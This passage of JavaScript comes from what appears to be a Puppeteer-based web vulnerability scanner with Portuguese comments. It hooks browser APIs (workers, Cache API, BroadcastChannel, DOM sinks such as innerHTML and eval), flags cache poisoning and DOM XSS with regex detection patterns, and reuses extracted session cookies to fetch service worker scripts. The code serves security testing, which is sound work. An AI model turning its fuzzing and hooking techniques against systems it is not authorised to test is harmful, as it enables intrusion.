          const blob = new OriginalBlob(...args);
          if (args[0]?.[0] && typeof args[0][0] === 'string') {
            const content = args[0][0];
            if (content.includes('self.') || content.includes('postMessage') ||
                content.includes('onmessage') || content.includes('importScripts')) {
              const blobId = Math.random().toString(36).substr(2, 9);
              blobContents.set(blobId, { content, timestamp: Date.now(), size: content.length });
              blob.__blobId = blobId;
            }
          }
          return blob;
        };
        // ── Cache API hook ─────────────────────────────────────────────────────
        window.__CACHE_PUTS__ = [];
        const _cacheOpen = window.caches?.open?.bind(window.caches);
        if (_cacheOpen) {
          window.caches.open = async function(cacheName) {
            const cacheInstance = await _cacheOpen(cacheName);
            const _put = cacheInstance.put.bind(cacheInstance);
            cacheInstance.put = async function(request, response) {
              try {
                const url = (typeof request === 'string')
                  ? request
                  : (request instanceof Request ? request.url : String(request));
                let bodyPreview = null;
                if (response && typeof response.clone === 'function') {
                  try {
                    const cloned = response.clone();
                    const text   = await cloned.text();
                    bodyPreview  = text.slice(0, 200);
                  } catch (_) { /* response não legível */ }
                }
                window.__CACHE_PUTS__.push({
                  cacheName,
                  requestUrl: url,
                  bodyPreview,
                  timestamp: Date.now(),
                });
              } catch (_) { /* hook não deve quebrar o fluxo normal */ }
              return _put(request, response);
            };
            return cacheInstance;
          };
        }

        const originalCreateObjectURL = OriginalURL.createObjectURL;
        window.URL.createObjectURL = function(blob) {
          const url = originalCreateObjectURL.call(this, blob);
          if (blob.__blobId) {
            window.__BLOB_WORKERS__ = window.__BLOB_WORKERS__ || new Map();
            const blobData = blobContents.get(blob.__blobId);
            if (blobData) window.__BLOB_WORKERS__.set(url, blobData);
          }
          return url;
        };

        // ── Worker hook (definição única e consolidada) ────────────────────────
        // [FIX Bug #1] A implementação anterior definia window.Worker duas vezes:
        // a primeira apenas detectava instâncias; a segunda (postMessage logger)
        // sobrescrevia referenciando OriginalWorker diretamente, causando:
        //   • push duplo em __ACTIVE_WORKER_INSTANCES__ (uma instância por wrapper)
        //   • log de postMessage patch no prototype nativo, não no wrapper final
        //   • _OrigWorkerForLog era declarado mas não usado (dead code)
        // Solução: uma única definição que faz detecção + logger worker→page + push único.
        window.__POSTMESSAGE_LOG__ = [];

        // Patch em Worker.prototype.postMessage para capturar page→worker.
        // Feito UMA VEZ aqui sobre OriginalWorker.prototype, antes de qualquer
        // wrapper — assim todas as instâncias criadas pelo wrapper abaixo herdam.
        const _origPostMessageProto = OriginalWorker.prototype.postMessage;
        OriginalWorker.prototype.postMessage = function(data, transfer) {
          try {
            window.__POSTMESSAGE_LOG__.push({
              direction: 'page→worker',
              data:      JSON.parse(JSON.stringify(data)),
              timestamp: Date.now(),
            });
          } catch { /* dados não-serializáveis — ignora */ }
          return _origPostMessageProto.call(this, data, transfer);
        };

        window.Worker = function(...args) {
          const worker    = new OriginalWorker(...args);
          const workerUrl = args[0];

          // Push único — apenas este wrapper empurra para __ACTIVE_WORKER_INSTANCES__
          window.__ACTIVE_WORKER_INSTANCES__.push(worker);

          const workerInfo = {
            url:      workerUrl,
            options:  args[1],
            timestamp: Date.now(),
            isBlob:    workerUrl?.startsWith('blob:'),
            isDataURL: workerUrl?.startsWith('data:'),
            type:     'web-worker',
          };
          if (workerUrl?.startsWith('blob:')) {
            const blobData = window.__BLOB_WORKERS__?.get(workerUrl);
            if (blobData) {
              workerInfo.blobContent = blobData.content;
              workerInfo.blobSize    = blobData.size;
            }
          }
          workers.push(workerInfo);
          window.__DETECTED_WORKERS__ = workers;

          // Captura worker→page via addEventListener na instância criada
          worker.addEventListener('message', (evt) => {
            try {
              window.__POSTMESSAGE_LOG__.push({
                direction: 'worker→page',
                data:      JSON.parse(JSON.stringify(evt.data)),
                timestamp: Date.now(),
              });
            } catch { /* ignora dados não-serializáveis */ }
          });

          return worker;
        };

        // ── [NEW] SharedWorker hook ────────────────────────────────────────────
        if (typeof OriginalSharedWorker !== 'undefined') {
          window.SharedWorker = function(...args) {
            const sw = new OriginalSharedWorker(...args);
            window.__SHARED_WORKERS__.push({
              url: args[0], name: args[1], timestamp: Date.now(), type: 'shared-worker'
            });
            return sw;
          };
        }

        // ── [NEW] MessageChannel hook ──────────────────────────────────────────
        if (typeof OriginalMessageChannel !== 'undefined') {
          window.MessageChannel = function() {
            const mc = new OriginalMessageChannel();
            window.__MESSAGE_CHANNELS__.push({ timestamp: Date.now(), type: 'MessageChannel' });
            return mc;
          };
        }

        // ── [NEW] BroadcastChannel hook ────────────────────────────────────────
        // Salva a instância real em __BROADCAST_CHANNEL_INSTANCES__ para que o
        // fuzzer possa chamar bc.postMessage() diretamente durante executeActiveFuzzing.
        // Também instala um listener onmessage na instância para capturar eco
        // (quando a aplicação faz bc.onmessage ou bc.addEventListener('message',...)):
        // o canal broadcast faz loopback — a page recebe as próprias mensagens se
        // houver outro listener ativo na mesma origem (ex: o SW).
        window.__BROADCAST_CHANNEL_INSTANCES__ = window.__BROADCAST_CHANNEL_INSTANCES__ || [];
        window.__BC_MESSAGE_LOG__              = window.__BC_MESSAGE_LOG__              || [];

        if (typeof OriginalBroadcastChannel !== 'undefined') {
          // Salva o construtor nativo para uso pelo fuzzer (_fuzzBroadcastChannels)
          // sem passar pelo wrapper — evita entradas duplicadas nos arrays de tracking.
          window.__ORIG_BC__ = OriginalBroadcastChannel;
          window.BroadcastChannel = function(name) {
            const bc = new OriginalBroadcastChannel(name);

            // Registra metadados
            window.__BROADCAST_CHANNELS__.push({ name, timestamp: Date.now(), type: 'BroadcastChannel' });

            // Guarda a instância para o fuzzer — indexada pelo mesmo slot do array de metadados
            window.__BROADCAST_CHANNEL_INSTANCES__.push({ name, bc });

            // Intercepta postMessage() chamados PELO APP nesta instância.
            // Registra apenas saídas (app → canal), não entradas (canal → app).
            //
            // Por que saídas e não entradas:
            //   A spec (HTML LS §9.5) garante que qualquer postMessage de um terceiro
            //   (incluindo o fuzzer) é entregue a TODAS as instâncias do mesmo canal
            //   na mesma origem. Se monitorássemos o evento 'message' (entrada), toda
            //   mensagem enviada pelo fuzzer apareceria no log — falso positivo garantido.
            //   Ao monitorar bc.postMessage() (saída), só registramos quando o app
            //   deliberadamente envia dados pelo canal, o que é evidência real de
            //   processamento ativo: o app recebeu o payload do fuzzer E decidiu
            //   re-emiti-lo, sem sanitização suficiente para remover a assinatura.
            const _origBcPostMessage = bc.postMessage.bind(bc);
            bc.postMessage = function(data, ...rest) {
              try {
                window.__BC_MESSAGE_LOG__.push({
                  channel:   name,
                  direction: 'sent-by-app',
                  data:      JSON.parse(JSON.stringify(data)),
                  timestamp: Date.now(),
                });
              } catch { /* ignora dados não-serializáveis */ }
              return _origBcPostMessage(data, ...rest);
            };

            return bc;
          };
        }

        // ── ServiceWorker hook ─────────────────────────────────────────────────
        if ('serviceWorker' in navigator) {
          const originalRegister = navigator.serviceWorker.register.bind(navigator.serviceWorker);
          navigator.serviceWorker.register = function(...args) {
            window.__SERVICE_WORKERS__ = window.__SERVICE_WORKERS__ || [];
            window.__SERVICE_WORKERS__.push({ url: args[0], options: args[1], timestamp: Date.now(), type: 'service-worker' });
            return originalRegister(...args);
          };
        }

        // ── DOM XSS Reverse Flow — Sink Hooks (Fix B + Fix A) ─────────────────
        //
        // Fix B: usa Object.getOwnPropertyDescriptor para capturar o setter
        // nativo antes de redefini-lo. O setter original é invocado via .call(this,v)
        // após o registro, garantindo que a renderização do DOM não seja quebrada.
        //
        // Fix A: em vez de acumular hits em window.__BW_SINK_HITS__ (perdido em
        // navegação/reload), dispara console.warn('[BW_XSS_HIT] ...') no momento
        // exato do hit. O listener page.on('console') do Puppeteer captura em
        // tempo real no processo Node.js, fora do contexto da aba.
        //
        // Limitações documentadas no finding:
        //   - same-origin only (cross-origin iframes não acessíveis via SOP)
        //   - frameworks (React/Vue/Angular) podem não chamar innerHTML diretamente
        //   - shadow DOM: sinks em ShadowRoot não são cobertos por Element.prototype
        (function installDomSinkHooks() {
          // Assinatura injetada pelo fuzzer — gerada dinamicamente em runtime,
          // compartilhada via closure para que os hooks saibam o que procurar.
          // window.__BW_FUZZ_SIG__ é populado pelo fuzzer antes de enviar payloads.

          // Helper: emite hit via console.warn para captura pelo listener Node.js
          // JSON.stringify seguro — evita quebrar se value contiver circular refs
          const emitHit = (sink, value, extra) => {
            let safeValue;
            try { safeValue = String(value).substring(0, 300); }
            catch { safeValue = '[non-stringifiable]'; }

            const hit = {
              sink,
              value_preview: safeValue,
              sig_found:     !!(window.__BW_FUZZ_SIG__ && safeValue.includes(window.__BW_FUZZ_SIG__)),
              timestamp:     Date.now(),
              ...extra,
            };
            // Fix A: disparo imediato via console — sobrevive a qualquer navegação
            try { console.warn('[BW_XSS_HIT] ' + JSON.stringify(hit)); } catch {}
          };

          // ── innerHTML / outerHTML ────────────────────────────────────────────
          // Fix B: captura descriptor de Element.prototype, não de window.
          // Element.prototype é o lugar correto — document.body.innerHTML,
          // div.innerHTML etc. todos herdam daqui.
          ['innerHTML', 'outerHTML'].forEach(prop => {
            const desc = Object.getOwnPropertyDescriptor(Element.prototype, prop);
            if (!desc || !desc.set) return; // browser não expõe — pula
            const originalSet = desc.set;
            Object.defineProperty(Element.prototype, prop, {
              configurable: true,
              enumerable:   desc.enumerable,
              get: desc.get,
              set: function(value) {
                emitHit(prop, value, { tag: this.tagName });
                // Fix B: invoca setter nativo — DOM continua funcionando normalmente
                return originalSet.call(this, value);
              },
            });
          });

          // ── insertAdjacentHTML ───────────────────────────────────────────────
          // Método em Element.prototype — não tem setter, é CallExpression.
          const origInsertAdjacentHTML = Element.prototype.insertAdjacentHTML;
          if (origInsertAdjacentHTML) {
            Element.prototype.insertAdjacentHTML = function(position, text) {
              emitHit('insertAdjacentHTML', text, { position });
              return origInsertAdjacentHTML.call(this, position, text);
            };
          }

          // ── document.write / document.writeln ────────────────────────────────
          // Fix B: descriptor em Document.prototype, não em window.document
          // (que é uma instância, não o protótipo).
          ['write', 'writeln'].forEach(method => {
            const orig = Document.prototype[method];
            if (!orig) return;
            Document.prototype[method] = function(...args) {
              emitHit(`document.${method}`, args.join(''), {});
              return orig.apply(this, args);
            };
          });

          // ── eval ─────────────────────────────────────────────────────────────
          // eval é uma propriedade de window — descriptor via window/globalThis.
          // Importante: redefine window.eval, não o eval léxico (que é uma keyword
          // e não pode ser redefinida — o hook só captura chamadas explícitas).
          const evalDesc = Object.getOwnPropertyDescriptor(window, 'eval')
                        || Object.getOwnPropertyDescriptor(globalThis, 'eval');
          if (evalDesc?.value) {
            const origEval = evalDesc.value;
            try {
              Object.defineProperty(window, 'eval', {
                configurable: true,
                writable:     true,
                value: function(code) {
                  emitHit('eval', code, {});
                  return origEval.call(this, code);
                },
              });
            } catch { /* alguns browsers protegem eval — ignora */ }
          }

          // ── setTimeout / setInterval com string ──────────────────────────────
          // Só intercepta quando o primeiro argumento é uma string (execução de
          // código). Quando é uma função, invoca normalmente sem registrar.
          ['setTimeout', 'setInterval'].forEach(fn => {
            const orig = window[fn];
            if (!orig) return;
            window[fn] = function(handler, delay, ...args) {
              if (typeof handler === 'string') {
                emitHit(fn, handler, { delay });
              }
              return orig.call(window, handler, delay, ...args);
            };
          });

          // ── srcdoc em <iframe> ───────────────────────────────────────────────
          // Vetor menos comum mas real: iframe.srcdoc = untrusted_html
          const srcdocDesc = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'srcdoc');
          if (srcdocDesc?.set) {
            const origSrcdocSet = srcdocDesc.set;
            Object.defineProperty(HTMLIFrameElement.prototype, 'srcdoc', {
              configurable: true,
              enumerable:   srcdocDesc.enumerable,
              get:          srcdocDesc.get,
              set: function(value) {
                emitHit('iframe.srcdoc', value, {});
                return origSrcdocSet.call(this, value);
              },
            });
          }
        })();

        // ── 2.2 postMessage Logger ─────────────────────────────────────────────
        // [FIX Bug #1] Logger page→worker e worker→page agora consolidados na
        // definição única de window.Worker acima. Bloco removido para evitar
        // dupla definição do construtor e push duplicado em __ACTIVE_WORKER_INSTANCES__.
      });

      log(`Navigating to target...`, 'cyan', `${icons.arrow} `);
      const gotoResponse = await page.goto(this.url, { waitUntil: 'networkidle2', timeout: this.options.timeout });

      // ── CSP Analysis — lê header HTTP e meta tags após navegação completa ───
      // Executado aqui porque:
      //   1. gotoResponse contém os headers HTTP reais da página autenticada
      //   2. page.evaluate() acessa o DOM completo (incluindo meta tags CSP)
      //   3. A sessão já foi injetada em _injectSession — política correta lida
      await this.analyzeCsp(page, gotoResponse);

      log(`Waiting ${this.options.waitTime}ms for workers...`, 'yellow', `${icons.time} `);
      await this.sleep(this.options.waitTime);

      const workerInfo = await page.evaluate(() => ({
        workers:          window.__DETECTED_WORKERS__  || [],
        serviceWorkers:   window.__SERVICE_WORKERS__   || [],
        sharedWorkers:    window.__SHARED_WORKERS__    || [],
        messageChannels:  window.__MESSAGE_CHANNELS__  || [],
        broadcastChannels:window.__BROADCAST_CHANNELS__|| [],
        postMessageLog:   window.__POSTMESSAGE_LOG__   || [],
        blobWorkersMap:   Array.from((window.__BLOB_WORKERS__ || new Map()).entries())
                            .map(([url, data]) => ({ url, ...data })),
        cachePuts:        window.__CACHE_PUTS__        || [],
      }));

      this.results.workers.active      = workerInfo.workers;
      this.results.service_workers     = workerInfo.serviceWorkers;
      this.results.shared_workers      = workerInfo.sharedWorkers;
      this.results.message_channels    = workerInfo.messageChannels;
      this.results.broadcast_channels  = workerInfo.broadcastChannels;
      this.results.postmessage_log     = workerInfo.postMessageLog;

      // ── Cache Poisoning: processa hits capturados pelo hook de runtime ──────
      if (workerInfo.cachePuts.length > 0) {
        log(`Cache API activity detected: ${workerInfo.cachePuts.length} put(s) intercepted`, 'yellow', `${icons.vuln} `);
        for (const hit of workerInfo.cachePuts) {
          const preview = hit.bodyPreview
            ? hit.bodyPreview.slice(0, 80).replace(/\n/g, ' ')
            : '(unreadable)';
          log(`  caches.put() → [${hit.cacheName}] ${hit.requestUrl} | body: ${preview}`, 'magenta', `${icons.worker} `);

          // ── Bug 4 Fix: heurística de cache poisoning baseada em padrões reais de injeção
          //
          // Problema anterior: /[?&=]/.test(hit.requestUrl) disparava em qualquer URL com
          // query string legítima (?page=1, ?lang=pt), gerando falsos positivos em massa.
          //
          // Nova abordagem — três camadas independentes, da mais específica para a mais geral:
          //
          //   Camada 1 — Body injection patterns (alta confiança):
          //     Detecta markup/código injetável no corpo da resposta cacheada.
          //     '<script', '<img', '<svg', '<iframe' etc. são indicadores fortes de injeção HTML.
          //     javascript: e data: são vetores de URI injection.
          //     event handlers inline (onerror=, onload=) confirmam tentativa de XSS.
          //
          //   Camada 2 — URL injection patterns (média confiança, sem falso positivo estrutural):
          //     Só considera a URL suspeita se contiver caracteres não-percentuais de injeção
          //     (<, >, ", ', `) ou esquemas perigosos (javascript:, data:, vbscript:).
          //     Query strings normais (?key=value) NÃO disparam esta camada.
          //
          //   Camada 3 — Taint corroboration (confirma origem controlável pelo atacante):
          //     Cruza a URL da requisição cacheada com os taint_fields coletados até agora
          //     (campos de e.data observados em postMessage) e com os taint_findings já
          //     produzidos pelo motor estático. Se qualquer campo tainted aparece na URL como
          //     parâmetro de query, a probabilidade de exploitabilidade é alta.
          //     Isso permite elevar a severidade de MEDIUM para HIGH quando há evidência
          //     de que o valor na URL vem de uma source controlável.
          //
          // Resultado:
          //   - Body com HTML injetável ou URL com caracteres de injeção → HIGH (exploitable)
          //   - URL com query string e parâmetro tainted corroborado → MEDIUM (needs-review)
          //   - URL com query string sem corroboração de taint → ignorado (sem finding)

          // Camada 1: body injection patterns
          const bodyInjection =
            /<script[\s>]/i.test(hit.bodyPreview || '')     ||
            /<img[\s>]/i.test(hit.bodyPreview || '')        ||
            /<svg[\s>]/i.test(hit.bodyPreview || '')        ||
            /<iframe[\s>]/i.test(hit.bodyPreview || '')     ||
            /javascript\s*:/i.test(hit.bodyPreview || '')   ||
            /data\s*:\s*text\s*\/\s*html/i.test(hit.bodyPreview || '') ||
            /on(?:error|load|click|message)\s*=/i.test(hit.bodyPreview || '') ||
            /[<>"'`]/.test(hit.bodyPreview || '');

          // Camada 2: URL injection patterns (sem query string genérica)
          const urlText = hit.requestUrl || '';
          const urlInjection =
            /[<>"'`]/.test(urlText)                        ||
            /javascript\s*:/i.test(urlText)                ||
            /data\s*:\s*text/i.test(urlText)               ||
            /vbscript\s*:/i.test(urlText);

          // Camada 3: taint corroboration — parâmetros de query cruzados com taint_fields
          // e taint_findings já produzidos até este ponto do scan
          let taintCorroborated = false;
          let taintedParam      = null;
          try {
            const parsedUrl = new URL(urlText, this.url);
            const taintedSources = new Set([
              ...this.results.taint_fields,
              // Extrai nomes de campos das fontes dos taint_findings já coletados
              ...this.results.taint_findings
                .map(tf => tf.source || '')
                .flatMap(src => {
                  // "e.data.scriptUrl [postMessage input]" → "scriptUrl"
                  const m = src.match(/\.(\w+)\s+\[/);
                  return m ? [m[1]] : [];
                }),
            ]);
            for (const [key] of parsedUrl.searchParams) {
              if (taintedSources.has(key)) {
                taintCorroborated = true;
                taintedParam      = key;
                break;
              }
            }
          } catch { /* URL relativa ou inválida — ignora taint corroboration */ }

          // Classifica e gera finding somente quando há evidência real
          const suspicious      = bodyInjection || urlInjection;
          const taintedQueryStr = !suspicious && taintCorroborated;

          if (suspicious || taintedQueryStr) {
            // Determina severidade e título conforme a camada que disparou
            let severity, cvss, title, description, evidenceNote;

            if (bodyInjection) {
              severity    = 'HIGH';
              cvss        = 8.1;
              title       = '[RUNTIME] caches.put() — injectable content in Response body → Cache Poisoning';
              description = 'O hook de runtime interceptou caches.put() com corpo de Response contendo markup ' +
                            'ou código injetável (tags HTML, javascript:, event handlers). Se essa resposta for ' +
                            'lida e inserida em sink de DOM, escala para XSS armazenado.';
              evidenceNote = `body_pattern: markup/script detectado no bodyPreview`;
            } else if (urlInjection) {
              severity    = 'HIGH';
              cvss        = 7.5;
              title       = '[RUNTIME] caches.put() — injection characters in Request URL → Cache Poisoning';
              description = 'A URL da requisição cacheada contém caracteres de injeção (<, >, ", \', `) ou ' +
                            'esquema perigoso (javascript:, data:). Indica tentativa de cache poisoning com ' +
                            'chave de Request controlável pelo atacante.';
              evidenceNote = `url_pattern: caracteres de injeção em "${urlText.substring(0, 100)}"`;
            } else {
              // taintedQueryStr
              severity    = 'MEDIUM';
              cvss        = 5.8;
              title       = '[RUNTIME] caches.put() — tainted query parameter in Request URL → Cache Poisoning (needs review)';
              description = `A URL da requisição cacheada contém o parâmetro "${taintedParam}" que foi ` +
                            `identificado como campo tainted pelo motor de análise (source controlável via postMessage). ` +
                            `Se o valor desse parâmetro influencia a chave ou o conteúdo do cache, o vetor é exploitável.`;
              evidenceNote = `taint_param: "${taintedParam}" encontrado em taint_fields/taint_findings`;
            }

            const finding = {
              id:           'CWE-525',
              title,
              severity,
              cvss,
              cwe:          'CWE-525',
              owasp:        'A04:2021 – Insecure Design',
              description,
              impact:       'Cache poisoning persistente: respostas controladas pelo atacante podem ser servidas a leituras futuras da aplicação.',
              exploitable:  severity === 'HIGH',
              order:        'second-order',
              status:       'ACTIVE',
              analysis_type:'RUNTIME',
              source_file:  this.url,
              cache_name:   hit.cacheName,
              request_url:  hit.requestUrl,
              body_preview: hit.bodyPreview ? hit.bodyPreview.slice(0, 200) : null,
              evidence_note: evidenceNote,
              taint_corroborated: taintCorroborated,
              tainted_param:      taintedParam,
              timestamp:    hit.timestamp,
            };
            this.results.vulnerabilities.active.push(finding);
            log(`  ↳ Cache write flagged [${severity}]: ${evidenceNote}`, severity === 'HIGH' ? 'red' : 'yellow', `${icons.vuln} `);
          }
        }
      }

      // Sumário do postMessage logger
      if (workerInfo.postMessageLog.length > 0) {
        const toWorker   = workerInfo.postMessageLog.filter(m => m.direction === 'page→worker').length;
        const fromWorker = workerInfo.postMessageLog.filter(m => m.direction === 'worker→page').length;
        log(`postMessage logger: ${workerInfo.postMessageLog.length} mensagem(ns) interceptada(s)` +
            ` (↓${toWorker} page→worker  ↑${fromWorker} worker→page)`, 'cyan', `${icons.code} `);

        // Extrai campos únicos de e.data para alimentar o fuzzer contextual (2.1)
        const dataFields = new Set();
        for (const msg of workerInfo.postMessageLog) {
          if (msg.data && typeof msg.data === 'object' && !Array.isArray(msg.data)) {
            Object.keys(msg.data).forEach(k => dataFields.add(k));
          }
        }
        if (dataFields.size > 0) {
          this.results.taint_fields = [...dataFields];
          log(`Campos observados em postMessage: ${[...dataFields].join(', ')}`, 'dim', `    ${icons.arrow} `);
        }
      }

      // [NEW] alertar sobre canais de mensagem encontrados
      if (workerInfo.messageChannels.length > 0) {
        log(`MessageChannel(s) detectado(s): ${workerInfo.messageChannels.length}`, 'yellow', `${icons.warning} `);
      }
      if (workerInfo.broadcastChannels.length > 0) {
        log(`BroadcastChannel(s) detectado(s): ${workerInfo.broadcastChannels.length}`, 'yellow', `${icons.warning} `);
        for (const bc of workerInfo.broadcastChannels) {
          log(`  Canal: "${bc.name}"`, 'dim', `  ${icons.bullet} `);
        }
      }

      if (workerInfo.blobWorkersMap.length > 0) {
        log(`\n${icons.dna} Blob workers capturados: ${workerInfo.blobWorkersMap.length}`, 'magenta');
        for (const blobWorker of workerInfo.blobWorkersMap) {
          this.results.blob_workers.push(blobWorker);
          const blobFilename = `blob-worker-${Date.now()}-${Math.random().toString(36).substr(2, 9)}.js`;
          const blobPath = join(this.options.outputDir, 'blob-workers', blobFilename);
          mkdirSync(join(this.options.outputDir, 'blob-workers'), { recursive: true });
          writeFileSync(blobPath, blobWorker.content);
          blobWorker.local_path = blobPath;
          log(`Capturado: ${blobFilename} (${blobWorker.size} bytes)`, 'green', `  ${icons.check} `);
          blobWorker.vulnerabilities = this.analyzeWorkerCode(blobWorker.content, blobFilename, 0);
          // Secret scan no blob worker
          const blobSecrets = this.scanSecrets(blobWorker.content, blobFilename);
          if (blobSecrets.length > 0) {
            this.results.secret_findings.push(...blobSecrets);
            log(`Secrets em blob worker: ${blobSecrets.length} encontrado(s)`, 'red', `  ${icons.star} `);
            for (const s of blobSecrets) {
              log(`  [${s.severity}] ${s.name} → ${s.redacted_value}`, 'red', `    🔑 `);
            }
          }
        }
      }

      // Fuzzing ativo antes de fechar o browser
      await this.executeActiveFuzzing(page);

      this.identifyBundles();

      // Phase 1.5: inspeciona SW targets enquanto browser ainda está aberto
      // (browser é passado diretamente pois phase1_5 precisa de browser.targets())
      await this.phase1_5_serviceWorkerInspection(browser, page);
    } finally {
      // [FIX] garante fechamento em qualquer cenário
      await browser.close();
    }
  }

  // ============================================================================
  // PHASE 1.5: SERVICE WORKER INSPECTION
  // Abordagem híbrida:
  //   A) Target Inspection (melhor esforço): usa browser.targets() para detectar
  //      targets do tipo service_worker e coletar estado de cache + escopo via
  //      target.worker(). Envolto em try/catch com fallback silencioso — se o
  //      SW ainda não estiver em estado activated ou a API mudar entre versões
  //      do Puppeteer, o scan continua normalmente.
  //   B) Auditoria Estática Primária: para cada SW registrado (capturado pelo
  //      hook de navigator.serviceWorker.register na Phase 1), faz fetch do
  //      script e roda o pipeline completo: taint engine + secret scanner +
  //      analyzeWorkerCode. Mesma cobertura dos bundles, sem depender de injeção
  //      de código no contexto isolado do SW.
  // ============================================================================
  async phase1_5_serviceWorkerInspection(browser, page) {
    if (this.results.service_workers.length === 0) {
      log('Nenhum Service Worker registrado — pulando Phase 1.5', 'dim', `${icons.info} `);
      return;
    }

    log('═'.repeat(80), 'cyan');
    log('PHASE 1.5: SERVICE WORKER INSPECTION', 'bright', `${icons.shield} `);
    log('═'.repeat(80), 'cyan');
    console.log('');
    log(`${this.results.service_workers.length} SW(s) registrado(s) detectado(s)`, 'cyan', `${icons.worker} `);

    // ── Extrai sessão ativa do Puppeteer para uso no fetch da Parte B ─────────
    // O processo Node.js não compartilha o jar de cookies nem os headers injetados
    // via page.setCookie() / request.continue({ headers }). Sem isso, requisições
    // a SWs protegidos por autenticação falhariam silenciosamente com 401/403.
    // Extraímos aqui — enquanto page ainda está aberta — para reusar em todos
    // os fetches da Parte B, independente de quantos SWs forem analisados.
    const swFetchHeaders = {};
    if (page) {
      try {
        const sessionCookies = await page.cookies();
        if (sessionCookies.length > 0) {
          swFetchHeaders['Cookie'] = sessionCookies
            .map(c => `${c.name}=${c.value}`)
            .join('; ');
          log(`Sessão extraída do Puppeteer: ${sessionCookies.length} cookie(s) para fetch de SW`, 'dim', `  ${icons.info} `);
        }
      } catch (cookieErr) {
        // page.cookies() pode falhar se a página já tiver navegado — não crítico
        log(`Aviso: não foi possível extrair cookies da sessão (${cookieErr.message})`, 'dim', `  ${icons.warning} `);
      }
    }
    if (this.options.authHeader) {
      swFetchHeaders['Authorization'] = this.options.authHeader;
    }
    const hasSessionHeaders = Object.keys(swFetchHeaders).length > 0;

    // ── Parte A: Target Inspection (melhor esforço) ──────────────────────────
    log('Parte A — Target Inspection (melhor esforço)...', 'blue', `${icons.microscope} `);
    try {
      // Aguarda até 3s para o SW atingir estado activated
      await this.sleep(3000);

      const swTargets = browser.targets().filter(t => t.type() === 'service_worker');
      if (swTargets.length === 0) {
        log('Nenhum target service_worker ativo encontrado (SW pode ainda estar installing)', 'dim', `  ${icons.info} `);
      }

      for (const target of swTargets) {
        const swUrl = target.url();
        log(`Target SW detectado: ${swUrl}`, 'cyan', `  ${icons.target} `);

        let cacheKeys   = [];
        let swScope     = null;
        let inspected   = false;

        try {
          const worker = await target.worker();
          if (worker) {
            // Coleta escopo e chaves de cache via evaluate no contexto do SW
            // [FIX B] Salva o handle do setTimeout para limpá-lo no ramo
            // vencedor do race — evita que o timer mantenha o event loop vivo
            // após o evaluate já ter retornado (memory/event-loop leak).
            let _swTimeoutHandle;
            const swState = await Promise.race([
              worker.evaluate(async () => {
                // self.registration.scope está disponível em ServiceWorkerGlobalScope
                const scope = self.registration?.scope ?? self.location?.origin ?? null;
                let keys = [];
                try {
                  const cacheNames = await caches.keys();
                  keys = cacheNames;
                } catch (_) { /* caches pode não estar acessível neste ponto */ }
                return { scope, cacheKeys: keys };
              }).finally(() => clearTimeout(_swTimeoutHandle)),
              new Promise((_, reject) => {
                // Timeout de 5s — SW pode estar bloqueado em fetch handler
                _swTimeoutHandle = setTimeout(() => reject(new Error('SW evaluate timeout')), 5000);
              }),
            ]);

            swScope   = swState.scope;
            cacheKeys = swState.cacheKeys;
            inspected = true;

            log(`  Escopo: ${swScope}`, 'green', `    ${icons.check} `);
            if (cacheKeys.length > 0) {
              log(`  Cache keys: ${cacheKeys.join(', ')}`, 'cyan', `    ${icons.info} `);
              // Finding informativo se há múltiplos caches — superfície de ataque maior
              if (cacheKeys.length > 3) {
                this.results.vulnerabilities.latent.push({
                  id:          'CWE-525',
                  title:       `Service Worker expõe ${cacheKeys.length} cache(s) — superfície de cache poisoning ampliada`,
                  severity:    'LOW',
                  cvss:        3.5,
                  cwe:         'CWE-525',
                  owasp:       'A04:2021 – Insecure Design',
                  description: `O SW em ${swUrl} mantém ${cacheKeys.length} caches ativos: ${cacheKeys.join(', ')}. Quanto maior o número de caches, maior a superfície para cache poisoning de segunda ordem.`,
                  impact:      'Superfície de ataque ampliada para cache poisoning',
                  status:      'LATENT',
                  source_file: swUrl,
                  analysis_type: 'SW-TARGET',
                });
              }
            } else {
              log('  Nenhuma cache key ativa encontrada', 'dim', `    ${icons.info} `);
            }
          }
        } catch (inspectErr) {
          log(`  Target inspection falhou (${inspectErr.message}) — continuando com análise estática`, 'dim', `    ${icons.warning} `);
        }

        // Registra resultado da inspeção de target
        const existing = this.results.sw_analysis.find(s => s.url === swUrl);
        if (existing) {
          existing.scope          = swScope;
          existing.cache_keys     = cacheKeys;
          existing.target_inspected = inspected;
        } else {
          this.results.sw_analysis.push({
            url: swUrl, scope: swScope, cache_keys: cacheKeys,
            source_type: 'service-worker', target_inspected: inspected,
            vulnerabilities: [], secrets: [], taint_findings: [],
          });
        }
      }
    } catch (targetErr) {
      // browser.targets() pode falhar em certos modos headless — fallback silencioso
      log(`Target inspection indisponível: ${targetErr.message}`, 'dim', `  ${icons.info} `);
    }

    // ── Parte B: Auditoria Estática Primária ─────────────────────────────────
    // [FIX C] Respeita a flag --no-static: se staticAnalysis estiver desativado,
    // pula o pipeline de análise (taint + secrets + AST) mas mantém a Parte A
    // (target inspection) que é puramente de coleta de estado, não de análise.
    if (!this.options.staticAnalysis) {
      log('Parte B — Análise estática desativada (--no-static)', 'dim', `  ${icons.info} `);
      console.log('');
      return;
    }

    log('Parte B — Auditoria Estática dos scripts de SW...', 'blue', `${icons.microscope} `);
    const swDir = join(this.options.outputDir, 'service-workers');
    mkdirSync(swDir, { recursive: true });

    for (const sw of this.results.service_workers) {
      const swUrlRaw = sw.url;
      if (!swUrlRaw || swUrlRaw.startsWith('blob:') || swUrlRaw.startsWith('data:')) continue;

      // [FIX A] Resolve URLs relativas (/sw.js, ./sw.js) contra this.url.
      // Node.js não tem contexto de origem — fetch('/sw.js') lança TypeError.
      let swUrl;
      try {
        swUrl = new URL(swUrlRaw, this.url).href;
      } catch {
        log(`  URL inválida: ${swUrlRaw}`, 'red', `    ${icons.cross} `);
        continue;
      }

      // [FIX Bug A] swFilename declarado ANTES do bloco try/fetch para evitar TDZ.
      // A variável era usada dentro do try (source_file nos CORS findings) mas
      // declarada com const após o bloco — ReferenceError fatal por Temporal Dead Zone.
      const swFilename = `sw-${basename(swUrl).replace(/[^a-zA-Z0-9._-]/g, '_')}`;

      log(`Analisando SW: ${basename(swUrl)}`, 'cyan', `  ${icons.worker} `);

      let swCode = null;
      try {
        const res = await fetch(swUrl, {
          headers: hasSessionHeaders ? swFetchHeaders : undefined,
        });

        if (!res.ok) {
          // Distingue erros de autenticação (401/403) de outros erros HTTP.
          // Sem essa distinção o operador não sabe se o SW simplesmente não existe
          // ou se está atrás de uma rota protegida que exige sessão adicional.
